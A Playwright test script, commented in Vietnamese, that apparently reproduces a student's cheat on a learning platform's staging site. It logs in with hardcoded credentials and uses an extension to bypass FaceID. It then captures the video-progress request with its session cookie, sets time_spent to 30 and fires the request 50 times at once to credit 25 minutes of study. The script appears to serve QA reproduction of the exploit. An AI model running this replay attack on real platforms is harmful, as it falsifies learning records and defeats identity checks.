import { test, chromium } from '@playwright/test';

test('Tái hiện chính xác cách Học Viên Hack (Spam API Video)', async () => {
  test.setTimeout(300000);

  const extensionPath = 'C:\\Users\\shenl\\Downloads\\extension\\extension';

  console.log('1. Khởi động trình duyệt + Extension (để vượt FaceID)...');
  const context = await chromium.launchPersistentContext('', {
    headless: false,
    args: [
      `--disable-extensions-except=${extensionPath}`,
      `--load-extension=${extensionPath}`,
      '--use-fake-ui-for-media-stream'
    ]
  });

  const page = context.pages().length > 0 ? context.pages()[0] : await context.newPage();

  console.log('--- Đăng nhập ---');
  await page.goto('https://test-staging.lotuslms.com/user/login');
  await page.waitForSelector('input[placeholder="Enter your login name"]');
  await page.fill('input[placeholder="Enter your login name"]', 'hai_staging');
  await page.fill('input[placeholder="Enter your password"]', '1');
  await page.click('button:has-text("Login")');
  await page.waitForTimeout(5000); 

  console.log('2. Đi tới khóa Video (Đạo đức giao thông)...');
  await page.goto('https://test-staging.lotuslms.com/student/ep/57280210');
  await page.waitForTimeout(3000);

  const courseLink = page.locator('a', { hasText: /Đạo đức/i }).first();
  if (await courseLink.isVisible()) await courseLink.click();
  await page.waitForTimeout(3000);

  let stolenRequest = null;

  // Học viên không hack API track-time, mà hack API "save-item-learning-time" chuyên dụng cho Video
  await page.route('**/course/api/save-item-learning-time*', async route => {
    const req = route.request();
    if (req.method() === 'POST' && !stolenRequest) {
        stolenRequest = {
            url: req.url(),
            headers: req.headers(),
            postData: req.postData()
        };
        console.log('✅ Đã bắt được Request Gốc của hệ thống!');
    }
    await route.continue();
  });

  const startBtn = page.locator('text="Xem giáo trình"').first();
  if (await startBtn.isVisible()) await startBtn.click();

  console.log('3. Đang xem Video. Chờ 40s để hệ thống tự bắn API báo cáo tiến độ lần đầu tiên...');
  
  // Click vào video để đảm bảo nó đang phát
  try {
      await page.waitForTimeout(5000);
      const videoEl = page.locator('video').first();
      if (await videoEl.isVisible()) {
          await videoEl.click({ force: true });
          console.log('Đã click play video!');
      }
  } catch(e) {}

  await page.waitForTimeout(40000);

  if (stolenRequest) {
      console.log('4. 😈 BẮT ĐẦU HACK: Spam liên tục y hệt tool của học viên!');
      // Tool của học viên spam 1-2s một lần, mỗi lần báo cáo đã học "30s".
      // Ta sẽ spam 50 lần cùng lúc (tương đương 50 * 30 = 1500 giây = 25 phút học)
      
      const { request: globalRequest } = require('@playwright/test');
      const apiContext = await globalRequest.newContext({
          extraHTTPHeaders: {
              'cookie': stolenRequest.headers['cookie'],
              'content-type': stolenRequest.headers['content-type']
          }
      });

      // Sửa time_spent trong payload thành 30 giống hệt mã nguồn của extension học viên
      const hackedPayload = stolenRequest.postData.replace(/(name="time_spent"[\r\n]+)[0-9.]+/g, '$1' + '30');

      let promises = [];
      for(let i = 0; i < 50; i++) {
          promises.push(apiContext.post(stolenRequest.url, { data: hackedPayload }));
      }
      
      await Promise.all(promises);
      console.log('🔥 Đã bắn xong 50 request! Hệ thống đã ghi nhận thêm 25 phút học cho 1 giây vừa rồi.');
  } else {
      console.log('❌ Không bắt được API. Video có thể chưa chạy, vui lòng thử lại.');
  }

  console.log('5. Quay lại xem thành quả hiện lên UI...');
  await page.goto('https://test-staging.lotuslms.com/student/ep/57280210');
  await page.waitForTimeout(5000); // Chờ UI tính toán
  
  await page.screenshot({ path: 'tests/student_hack_result.png', fullPage: true });
  console.log('📸 Đã chụp ảnh kết quả: tests/student_hack_result.png');

  await context.close();
});
